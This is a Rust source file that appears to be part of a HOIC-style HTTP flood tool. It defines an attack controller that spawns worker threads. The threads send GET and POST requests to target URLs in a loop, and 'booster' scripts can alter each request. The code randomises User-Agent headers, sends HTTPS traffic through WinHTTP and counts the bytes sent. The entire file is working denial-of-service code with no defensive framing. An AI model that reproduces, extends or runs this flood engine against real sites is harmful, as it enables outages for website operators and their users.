//! HOIC HTTP flood engine: worker threads execute booster scripts per request.

use std::ffi::c_void;
use std::io::{Read, Write};
use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread::{self, JoinHandle};
use std::time::Duration;

use crate::hoic::booster::Booster;

#[derive(Clone, Debug)]
pub struct TargetSpec {
    pub url: String,
    pub power: i32,
    pub booster: String,
}

pub struct AttackController {
    stop: Arc<AtomicBool>,
    handles: Vec<JoinHandle<()>>,
    pub total_bytes: Arc<AtomicU64>,
}

impl AttackController {
    pub fn start(
        targets: Vec<TargetSpec>,
        boosters: Vec<Option<Booster>>,
        threads: usize,
        total_bytes: Arc<AtomicU64>,
    ) -> AttackController {
        let stop = Arc::new(AtomicBool::new(false));
        let mut handles = Vec::new();
        let n = threads.max(1);
        for index in 0..n {
            let stop = stop.clone();
            let targets = targets.clone();
            let boosters = boosters.clone();
            let total = total_bytes.clone();
            let handle = thread::Builder::new()
                .name(format!("hoic-worker-{}", index))
                .spawn(move || {
                    run_worker(&targets, &boosters, &total, &stop);
                });
            if let Ok(h) = handle {
                handles.push(h);
            }
        }
        AttackController {
            stop,
            handles,
            total_bytes,
        }
    }

    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        for h in self.handles.drain(..) {
            let _ = h.join();
        }
    }

    pub fn is_running(&self) -> bool {
        !self.stop.load(Ordering::Relaxed)
    }
}

impl Drop for AttackController {
    fn drop(&mut self) {
        self.stop();
    }
}

fn run_worker(
    targets: &[TargetSpec],
    boosters: &[Option<Booster>],
    total: &Arc<AtomicU64>,
    stop: &Arc<AtomicBool>,
) {
    if targets.is_empty() {
        return;
    }
    let mut cursor = 0usize;
    while !stop.load(Ordering::Relaxed) {
        let idx = cursor % targets.len();
        cursor = cursor.wrapping_add(1);
        let target = &targets[idx];
        let booster = boosters.get(idx).and_then(|b| b.as_ref());
        let sockets = match target.power {
            0 => 1,
            1 => 2,
            _ => 4,
        };
        for _ in 0..sockets {
            if stop.load(Ordering::Relaxed) {
                break;
            }
            let _ = send_once(target, booster, total);
        }
        thread::sleep(Duration::from_millis(1));
    }
}

#[derive(Debug)]
struct UrlParts {
    https: bool,
    host: String,
    port: u16,
    path: String,
    host_header: String,
}

fn parse_url(raw: &str) -> Option<UrlParts> {
    let raw = raw.trim();
    let lower = raw.to_ascii_lowercase();
    let (https, rest) = if let Some(r) = lower.strip_prefix("https://") {
        (true, &raw[raw.len() - r.len()..])
    } else if let Some(r) = lower.strip_prefix("http://") {
        (false, &raw[raw.len() - r.len()..])
    } else {
        return None;
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    if authority.is_empty() {
        return None;
    }
    let default_port = if https { 443 } else { 80 };
    let (host, port) = if let Some(stripped) = authority.strip_prefix('[') {
        // IPv6 literal [::1]:port
        let end = stripped.find(']')?;
        let host = stripped[..end].to_string();
        let tail = &stripped[end + 1..];
        let port = tail
            .strip_prefix(':')
            .and_then(|p| p.parse::<u16>().ok())
            .unwrap_or(default_port);
        (host, port)
    } else if let Some((h, p)) = authority.rsplit_once(':') {
        let port = p.parse::<u16>().ok()?;
        (h.to_string(), port)
    } else {
        (authority.to_string(), default_port)
    };
    let host_header = if port == default_port {
        authority.to_string()
    } else {
        authority.to_string()
    };
    Some(UrlParts {
        https,
        host,
        port,
        path: path.to_string(),
        host_header,
    })
}

fn header_present(headers: &[String], name: &str) -> bool {
    let prefix = format!("{}:", name.to_ascii_lowercase());
    headers
        .iter()
        .any(|h| h.to_ascii_lowercase().starts_with(&prefix))
}

fn send_once(
    target: &TargetSpec,
    booster: Option<&Booster>,
    total: &Arc<AtomicU64>,
) -> Result<(), ()> {
    let bytes_so_far = total.load(Ordering::Relaxed);
    let (url, use_post, post_buffer, script_headers) = match booster {
        Some(b) => {
            let res = b.evaluate(&target.url, target.power, bytes_so_far);
            (res.url, res.use_post, res.post_buffer, res.headers)
        }
        None => (target.url.clone(), false, String::new(), Vec::new()),
    };
    let parts = match parse_url(&url) {
        Some(p) => p,
        None => return Err(()),
    };
    let mut headers = script_headers;
    if !header_present(&headers, "Host") {
        headers.insert(0, format!("Host: {}", parts.host_header));
    }
    if !header_present(&headers, "User-Agent") {
        headers.push(format!("User-Agent: {}", crate::common::random_user_agent()));
    }
    if use_post {
        if !header_present(&headers, "Content-Type") {
            headers.push("Content-Type: application/x-www-form-urlencoded".into());
        }
        headers.push(format!("Content-Length: {}", post_buffer.len()));
    }
    if !header_present(&headers, "Connection") && !header_present(&headers, "Proxy-Connection") {
        headers.push("Connection: close".into());
    }
    let method = if use_post { "POST" } else { "GET" };
    let head = format!(
        "{} {} HTTP/1.1\r\n{}\r\n\r\n",
        method,
        parts.path,
        headers.join("\r\n")
    );
    let sent = head.len() + if use_post { post_buffer.len() } else { 0 };
    if parts.https {
        winhttp_send(&parts, method, &headers, if use_post { Some(post_buffer.as_str()) } else { None })?;
    } else {
        let addr = resolve(&parts.host, parts.port)?;
        let mut stream = TcpStream::connect_timeout(&addr, Duration::from_secs(5)).map_err(|_| ())?;
        let _ = stream.set_nodelay(true);
        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
        let _ = stream.set_read_timeout(Some(Duration::from_millis(800)));
        let mut buf = Vec::with_capacity(head.len() + post_buffer.len());
        buf.extend_from_slice(head.as_bytes());
        if use_post {
            buf.extend_from_slice(post_buffer.as_bytes());
        }
        stream.write_all(&buf).map_err(|_| ())?;
        let mut sink = [0u8; 512];
        let _ = stream.read(&mut sink);
    }
    total.fetch_add(sent as u64, Ordering::Relaxed);
    Ok(())
}

fn resolve(host: &str, port: u16) -> Result<SocketAddr, ()> {
    if let Ok(ip) = host.parse::<std::net::IpAddr>() {
        return Ok(SocketAddr::new(ip, port));
    }
    let iter = (host, port).to_socket_addrs().map_err(|_| ())?;
    let all: Vec<SocketAddr> = iter.collect();
    all.iter()
        .find(|a| a.is_ipv4())
        .or_else(|| all.first())
        .copied()
        .ok_or(())
}

// ---- WinHTTP (HTTPS targets) ----------------------------------------------

#[link(name = "winhttp")]
unsafe extern "system" {
    fn WinHttpOpen(
        pszAgentW: *const u16,
        dwAccessType: u32,
        pszProxyW: *const u16,
        pszProxyBypassW: *const u16,
        dwFlags: u32,
    ) -> isize;
    fn WinHttpConnect(
        hSession: isize,
        pswzServerName: *const u16,
        nServerPort: u16,
        dwReserved: u32,
    ) -> isize;
    fn WinHttpOpenRequest(
        hConnect: isize,
        pwszVerb: *const u16,
        pwszObjectName: *const u16,
        pwszVersion: *const u16,
        pwszReferrer: *const u16,
        ppwszAcceptTypes: *const *const u16,
        dwFlags: u32,
    ) -> isize;
    fn WinHttpSendRequest(
        hRequest: isize,
        lpszHeaders: *const u16,
        dwHeadersLength: u32,
        lpOptional: *const c_void,
        dwOptionalLength: u32,
        dwTotalLength: u32,
        dwContext: usize,
    ) -> i32;
    fn WinHttpReceiveResponse(hRequest: isize, lpReserved: *mut c_void) -> i32;
    fn WinHttpSetTimeouts(
        hInternet: isize,
        nResolveTimeout: i32,
        nConnectTimeout: i32,
        nSendTimeout: i32,
        nReceiveTimeout: i32,
    ) -> i32;
    fn WinHttpCloseHandle(hInternet: isize) -> i32;
}

const WINHTTP_ACCESS_TYPE_NO_PROXY: u32 = 1;
const WINHTTP_FLAG_SECURE: u32 = 0x00800000;

fn winhttp_send(
    parts: &UrlParts,
    method: &str,
    headers: &[String],
    body: Option<&str>,
) -> Result<(), ()> {
    let agent = crate::win32::wide("HOIC-RS/2.1");
    let hostw = crate::win32::wide(&parts.host);
    let session = unsafe {
        WinHttpOpen(
            agent.as_ptr(),
            WINHTTP_ACCESS_TYPE_NO_PROXY,
            std::ptr::null(),
            std::ptr::null(),
            0,
        )
    };
    if session == 0 {
        return Err(());
    }
    unsafe {
        WinHttpSetTimeouts(session, 5000, 5000, 5000, 5000);
    }
    let conn = unsafe { WinHttpConnect(session, hostw.as_ptr(), parts.port, 0) };
    if conn == 0 {
        unsafe { WinHttpCloseHandle(session) };
        return Err(());
    }
    let verb = crate::win32::wide(method);
    let pathw = crate::win32::wide(&parts.path);
    let req = unsafe {
        WinHttpOpenRequest(
            conn,
            verb.as_ptr(),
            pathw.as_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            WINHTTP_FLAG_SECURE,
        )
    };
    if req == 0 {
        unsafe {
            WinHttpCloseHandle(conn);
            WinHttpCloseHandle(session);
        }
        return Err(());
    }
    let header_block = headers.join("\r\n");
    let headers_w = crate::win32::wide(&header_block);
    let (hptr, hlen) = if header_block.is_empty() {
        (std::ptr::null(), 0u32)
    } else {
        (headers_w.as_ptr(), (headers_w.len() - 1) as u32)
    };
    let body_bytes = body.map(|b| b.as_bytes()).unwrap_or(&[]);
    let ok = unsafe {
        WinHttpSendRequest(
            req,
            hptr,
            hlen,
            if body_bytes.is_empty() {
                std::ptr::null()
            } else {
                body_bytes.as_ptr() as *const c_void
            },
            body_bytes.len() as u32,
            body_bytes.len() as u32,
            0,
        )
    } != 0
        && unsafe { WinHttpReceiveResponse(req, std::ptr::null_mut()) } != 0;
    unsafe {
        WinHttpCloseHandle(req);
        WinHttpCloseHandle(conn);
        WinHttpCloseHandle(session);
    }
    if ok {
        Ok(())
    } else {
        Err(())
    }
}
